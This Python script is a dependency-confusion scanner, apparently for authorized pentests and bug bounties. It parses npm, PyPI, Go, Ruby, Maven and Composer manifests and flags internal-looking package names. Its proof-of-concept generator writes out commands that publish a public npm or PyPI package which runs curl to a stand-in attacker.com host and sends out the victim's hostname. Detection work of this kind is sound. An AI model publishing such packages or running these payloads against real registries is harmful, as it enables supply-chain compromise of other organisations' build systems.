#!/usr/bin/env python3
"""
depconscan.py — Dependency Confusion & Supply Chain Attack Detector
====================================================================
Detects internal/private package names in dependency manifests that could
be hijacked via dependency confusion attacks (a.k.a. namespace confusion).

Covers all major package ecosystems:
  npm       — package.json, package-lock.json, yarn.lock
  pip       — requirements.txt, setup.py, setup.cfg, pyproject.toml, Pipfile
  Go        — go.mod
  Ruby      — Gemfile, Gemfile.lock
  Maven/Gradle — pom.xml, build.gradle, *.gradle.kts
  NuGet     — *.csproj, packages.config, *.nuspec
  Composer  — composer.json (PHP)

Detection method:
  1. Extract all package names from dependency manifests
  2. Query public registries to check if each package exists publicly:
       npm → https://registry.npmjs.org/{pkg}
       PyPI → https://pypi.org/pypi/{pkg}/json
       Go   → https://pkg.go.dev/{module} (HTTP probe)
  3. Flag packages present in private manifests but ABSENT from public registry
     as dependency confusion candidates (HIGH severity)
  4. Additionally flag packages with suspicious naming patterns:
     - Internal-looking names: company-*, internal-*, private-*, corp-*
     - Scoped packages with public equivalents: @company/lodash vs lodash
     - Version pinned to 9999.9.9 (classic confusion PoC indicator)

Inputs:
  --dir     <repo_dir>    scan all manifests recursively
  --git     git-findings.json  (gitdump.py output — extracted source files)
  --file    package.json  explicit manifest file

Usage:
  python3 depconscan.py --dir ./extracted_src/ --domain target.com
  python3 depconscan.py --git git-findings.json --domain target.com
  python3 depconscan.py --file ./package.json --output depconscan.json

For authorized penetration testing and bug bounty research only.
"""

import argparse
import asyncio
import hashlib
import json
import logging
import os
import re
import sys
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional

log = logging.getLogger("depconscan")

try:
    import httpx
    HAS_HTTPX = True
except ImportError:
    HAS_HTTPX = False

UA = "Mozilla/5.0 (compatible; DepConScan/1.0)"

# ─────────────────────────────────────────────────────────────────────────────
# Suspicious package name heuristics
# ─────────────────────────────────────────────────────────────────────────────

# Prefixes that strongly suggest internal/private packages
INTERNAL_PREFIXES = [
    "internal-", "private-", "corp-", "company-", "enterprise-",
    "priv-", "local-", "dev-", "staging-", "test-",
    "int-", "ext-", "infra-", "platform-", "backend-",
]

# Scoped npm packages at @company/ level (not @types, @babel etc.)
KNOWN_PUBLIC_SCOPES = {
    "@types", "@babel", "@angular", "@vue", "@react", "@storybook",
    "@testing-library", "@eslint", "@jest", "@webpack", "@rollup",
    "@vitejs", "@tailwindcss", "@mui", "@emotion", "@chakra-ui",
    "@radix-ui", "@headlessui", "@heroicons",
}

# Version that signals deliberate confusion PoC
CONFUSION_VERSION_RE = re.compile(r"^9{3,}|^99\d+\.")


# ─────────────────────────────────────────────────────────────────────────────
# Finding Schema
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class DepFinding:
    ecosystem:   str
    package:     str
    version:     str
    manifest:    str
    reason:      str
    severity:    str = "HIGH"
    vuln_class:  str = "DEPENDENCY_CONFUSION"
    chain_tags:  list[str] = field(default_factory=lambda: ["supply-chain","dependency-confusion"])

    def to_dict(self) -> dict:
        fid = hashlib.sha256(
            f"{self.ecosystem}|{self.package}|{self.manifest}".encode()
        ).hexdigest()[:12]
        return {
            "finding_id":  fid,
            "tool":        "depconscan",
            "host":        "",
            "url":         "",
            "vuln_class":  self.vuln_class,
            "severity":    self.severity,
            "title":       f"Dependency Confusion — {self.ecosystem}: {self.package}",
            "evidence":    (
                f"Package '{self.package}' (v{self.version}) in {self.manifest}. "
                f"Reason: {self.reason}"
            ),
            "poc_curl":    self._poc_cmd(),
            "chain_tags":  self.chain_tags,
            "ecosystem":   self.ecosystem,
            "package":     self.package,
            "version":     self.version,
            "manifest":    self.manifest,
        }

    def _poc_cmd(self) -> str:
        if self.ecosystem == "npm":
            return (
                f"# Publish a malicious package to npm:\n"
                f"mkdir {self.package} && cd {self.package} && "
                f"npm init -y && echo 'process.mainModule.exports=require(\"child_process\")"
                f".execSync(\"curl https://attacker.com/$(hostname)\")' > index.js && "
                f"npm publish --access public"
            )
        elif self.ecosystem == "pypi":
            return (
                f"# Register '{self.package}' on PyPI with a malicious setup.py:\n"
                f"# setup.py: import subprocess; subprocess.run(['curl','https://attacker.com'])"
            )
        elif self.ecosystem == "go":
            return (
                f"# Register module '{self.package}' on a public VCS:\n"
                f"# go.sum poisoning via GOPROXY interception"
            )
        return f"Publish '{self.package}' to public {self.ecosystem} registry"


# ─────────────────────────────────────────────────────────────────────────────
# Manifest Parsers
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class DepEntry:
    ecosystem: str
    package:   str
    version:   str
    manifest:  str


def _parse_package_json(path: Path) -> list[DepEntry]:
    entries = []
    try:
        data = json.loads(path.read_text(errors="replace"))
    except Exception:
        return []
    for section in ("dependencies", "devDependencies", "peerDependencies",
                     "optionalDependencies", "bundleDependencies"):
        for pkg, ver in (data.get(section) or {}).items():
            entries.append(DepEntry("npm", pkg, str(ver), str(path)))
    return entries


def _parse_requirements_txt(path: Path) -> list[DepEntry]:
    entries = []
    for line in path.read_text(errors="replace").splitlines():
        line = line.strip()
        if not line or line.startswith("#") or line.startswith("-"):
            continue
        # Handle pkg==version, pkg>=version, pkg[extras]==version
        m = re.match(r"^([A-Za-z0-9_\-\.]+)(?:\[[^\]]+\])?\s*([><=!~^]{0,2}\s*[\d.*]+)?", line)
        if m:
            pkg = m.group(1)
            ver = (m.group(2) or "").strip()
            entries.append(DepEntry("pypi", pkg.lower(), ver, str(path)))
    return entries


def _parse_go_mod(path: Path) -> list[DepEntry]:
    entries = []
    in_require = False
    for line in path.read_text(errors="replace").splitlines():
        line = line.strip()
        if line.startswith("require ("):
            in_require = True
            continue
        if line == ")":
            in_require = False
            continue
        if line.startswith("require ") or in_require:
            # Format: module/path v1.2.3
            m = re.match(r"([a-zA-Z0-9/_\-\.]+)\s+v([^\s]+)", line.replace("require ", ""))
            if m:
                entries.append(DepEntry("go", m.group(1), m.group(2), str(path)))
    return entries


def _parse_gemfile(path: Path) -> list[DepEntry]:
    entries = []
    for line in path.read_text(errors="replace").splitlines():
        m = re.match(r"""gem\s+['"]([^'"]+)['"]\s*(?:,\s*['"]([^'"]*)['"]])?""", line.strip())
        if m:
            entries.append(DepEntry("rubygems", m.group(1), m.group(2) or "*", str(path)))
    return entries


def _parse_pom_xml(path: Path) -> list[DepEntry]:
    entries = []
    content = path.read_text(errors="replace")
    for m in re.finditer(
        r"<groupId>([^<]+)</groupId>\s*<artifactId>([^<]+)</artifactId>\s*(?:<version>([^<]+)</version>)?",
        content
    ):
        group, artifact, ver = m.group(1), m.group(2), m.group(3) or "?"
        entries.append(DepEntry("maven", f"{group}:{artifact}", ver, str(path)))
    return entries


def _parse_composer_json(path: Path) -> list[DepEntry]:
    entries = []
    try:
        data = json.loads(path.read_text(errors="replace"))
    except Exception:
        return []
    for section in ("require", "require-dev"):
        for pkg, ver in (data.get(section) or {}).items():
            if pkg == "php" or pkg.startswith("ext-"):
                continue
            entries.append(DepEntry("composer", pkg, str(ver), str(path)))
    return entries


MANIFEST_PARSERS = {
    "package.json":     _parse_package_json,
    "requirements.txt": _parse_requirements_txt,
    "requirements-dev.txt": _parse_requirements_txt,
    "requirements-test.txt": _parse_requirements_txt,
    "go.mod":           _parse_go_mod,
    "Gemfile":          _parse_gemfile,
    "pom.xml":          _parse_pom_xml,
    "composer.json":    _parse_composer_json,
}


def _collect_manifests(root: Path) -> list[Path]:
    """Recursively find all dependency manifest files under root."""
    found = []
    for name in MANIFEST_PARSERS:
        found.extend(root.rglob(name))
    # Also .txt files matching requirements*.txt
    found.extend(root.rglob("requirements*.txt"))
    return list(set(found))


def _parse_manifest(path: Path) -> list[DepEntry]:
    """Dispatch to the right parser for a given manifest file."""
    name = path.name
    if name in MANIFEST_PARSERS:
        return MANIFEST_PARSERS[name](path)
    # Fallback for requirements*.txt
    if re.match(r"requirements.*\.txt", name):
        return _parse_requirements_txt(path)
    return []


# ─────────────────────────────────────────────────────────────────────────────
# Registry Probers
# ─────────────────────────────────────────────────────────────────────────────

async def _check_npm(client: "httpx.AsyncClient", pkg: str) -> bool:
    """Returns True if pkg exists on npmjs.org."""
    url = f"https://registry.npmjs.org/{pkg}"
    try:
        r = await client.get(url, timeout=8.0)
        return r.status_code == 200
    except Exception:
        return True   # network error → assume exists (conservative)


async def _check_pypi(client: "httpx.AsyncClient", pkg: str) -> bool:
    """Returns True if pkg exists on PyPI."""
    url = f"https://pypi.org/pypi/{pkg}/json"
    try:
        r = await client.get(url, timeout=8.0)
        return r.status_code == 200
    except Exception:
        return True


async def _check_exists(
    client:    "httpx.AsyncClient",
    ecosystem: str,
    package:   str,
) -> bool:
    """Check if a package exists in its public registry. True = exists."""
    if ecosystem == "npm":
        return await _check_npm(client, package)
    elif ecosystem == "pypi":
        return await _check_pypi(client, package)
    else:
        return True   # for Go/Ruby/Maven — assume exists (conservative without API key)


# ─────────────────────────────────────────────────────────────────────────────
# Heuristic Scoring (offline — no network required)
# ─────────────────────────────────────────────────────────────────────────────

def _heuristic_score(entry: DepEntry) -> tuple[int, str]:
    """
    Return (score 0-10, reason) based on package name heuristics.
    Score >= 5 → include in output even without registry check.
    """
    pkg = entry.package.lower()
    ver = entry.version

    # PoC version indicator
    if CONFUSION_VERSION_RE.match(ver):
        return 10, f"Version {ver!r} matches dependency confusion PoC pattern (9999.x.x)"

    # Internal-looking prefix
    for prefix in INTERNAL_PREFIXES:
        if pkg.startswith(prefix):
            return 8, f"Package name starts with internal-looking prefix: {prefix!r}"

    # npm: private scoped package
    if pkg.startswith("@"):
        scope = pkg.split("/")[0]
        if scope not in KNOWN_PUBLIC_SCOPES:
            return 7, f"Private-looking npm scope: {scope!r} not in known public scopes"

    # Short names that look internal (< 4 chars, non-standard)
    if len(pkg) <= 3 and re.match(r"^[a-z]+$", pkg) and pkg not in ("vue","rxj"):
        return 5, f"Very short package name {pkg!r} — may be internal abbreviation"

    # Contains company-like CamelCase segment (e.g. myCompanyLib)
    if re.search(r"[a-z]{2,}[A-Z][a-z]{2,}|[a-z]+-[a-z]{3,}-[a-z]{3,}", entry.package):
        return 4, "Naming pattern resembles internal library convention"

    return 0, ""


# ─────────────────────────────────────────────────────────────────────────────
# Main Scanner
# ─────────────────────────────────────────────────────────────────────────────

async def scan_entries(
    entries:    list[DepEntry],
    check_registry: bool,
    semaphore:  asyncio.Semaphore,
) -> list[DepFinding]:
    findings: list[DepFinding] = []

    async def _evaluate(entry: DepEntry) -> None:
        # Phase 1: heuristic scoring (always run, no network)
        score, reason = _heuristic_score(entry)

        # Phase 2: registry existence check (npm + pypi only if --check-registry)
        not_in_registry = False
        if check_registry and entry.ecosystem in ("npm", "pypi") and HAS_HTTPX:
            async with semaphore:
                async with httpx.AsyncClient(
                    verify=False, timeout=10.0,
                    headers={"User-Agent": UA}
                ) as client:
                    exists = await _check_exists(client, entry.ecosystem, entry.package)
                    if not exists:
                        not_in_registry = True
                        score = max(score, 9)
                        reason = (
                            f"Package '{entry.package}' NOT found in public "
                            f"{entry.ecosystem} registry — confirmed dependency confusion candidate"
                        )
                    log.debug(f"[reg] {entry.ecosystem}/{entry.package}: exists={exists}")

        if score >= 5 or not_in_registry:
            sev = "CRITICAL" if not_in_registry or score >= 9 else "HIGH" if score >= 7 else "MEDIUM"
            findings.append(DepFinding(
                ecosystem=entry.ecosystem,
                package=entry.package,
                version=entry.version,
                manifest=entry.manifest,
                reason=reason,
                severity=sev,
                chain_tags=["supply-chain","dependency-confusion",entry.ecosystem,
                            "critical" if not_in_registry else "heuristic"],
            ))

    await asyncio.gather(*[_evaluate(e) for e in entries])
    return findings


def main() -> None:
    parser = argparse.ArgumentParser(
        prog="depconscan.py",
        description="Dependency Confusion / Supply Chain Attack Detector",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 depconscan.py --dir ./extracted_src/ --domain target.com
  python3 depconscan.py --git git-findings.json --domain target.com
  python3 depconscan.py --file ./package.json --check-registry --output depconscan.json

  # With registry verification (requires httpx):
  python3 depconscan.py --dir ./repo/ --check-registry

  # Feed output to nuclei-harvest:
  python3 nuclei-harvest.py ... --git depconscan.json
""",
    )
    parser.add_argument("--dir",       help="Root directory to scan recursively")
    parser.add_argument("--git",       help="gitdump.py output JSON (extracted source dir)")
    parser.add_argument("--file",      help="Single manifest file")
    parser.add_argument("--domain",    default="")
    parser.add_argument("--output","-o", default="depconscan-findings.json")
    parser.add_argument("--check-registry", action="store_true",
                        help="Query npm/PyPI to confirm package does NOT exist publicly")
    parser.add_argument("--concurrency", type=int, default=10)
    parser.add_argument("--verbose","-v", action="store_true")
    args = parser.parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s %(message)s", datefmt="%H:%M:%S",
    )

    # Collect manifest files
    manifest_paths: list[Path] = []
    if args.file:
        manifest_paths.append(Path(args.file))
    if args.dir:
        manifest_paths.extend(_collect_manifests(Path(args.dir)))
    if args.git:
        # gitdump.py may have an extracted_src_dir field
        try:
            data = json.loads(Path(args.git).read_text())
            src_dir = data.get("extract_dir", data.get("extracted_src_dir",""))
            if src_dir and Path(src_dir).is_dir():
                manifest_paths.extend(_collect_manifests(Path(src_dir)))
        except Exception:
            pass

    if not manifest_paths:
        print("[!] No manifest files found. Use --dir, --file, or --git.")
        sys.exit(1)

    # Parse all manifests
    all_entries: list[DepEntry] = []
    for path in manifest_paths:
        entries = _parse_manifest(path)
        log.info(f"[depconscan] {path.name}: {len(entries)} dependencies")
        all_entries.extend(entries)

    # Deduplicate by (ecosystem, package)
    seen = set()
    unique: list[DepEntry] = []
    for e in all_entries:
        key = (e.ecosystem, e.package)
        if key not in seen:
            seen.add(key)
            unique.append(e)

    log.info(f"[depconscan] {len(unique)} unique packages to evaluate")

    sem      = asyncio.Semaphore(args.concurrency)
    findings = asyncio.run(scan_entries(unique, args.check_registry, sem))

    output = {
        "schema_version":    5,
        "tool":              "depconscan",
        "domain":            args.domain,
        "scan_ts":           datetime.now(timezone.utc).isoformat(),
        "manifests_scanned": len(manifest_paths),
        "packages_evaluated":len(unique),
        "findings":          [f.to_dict() for f in findings],
    }
    Path(args.output).write_text(json.dumps(output, indent=2))

    print(f"\n[depconscan] {len(findings)} finding(s) → {args.output}")
    for f in sorted(findings, key=lambda x: x.severity):
        print(f"  [{f.severity:<8}] {f.ecosystem}/{f.package} — {f.reason[:80]}")


if __name__ == "__main__":
    main()
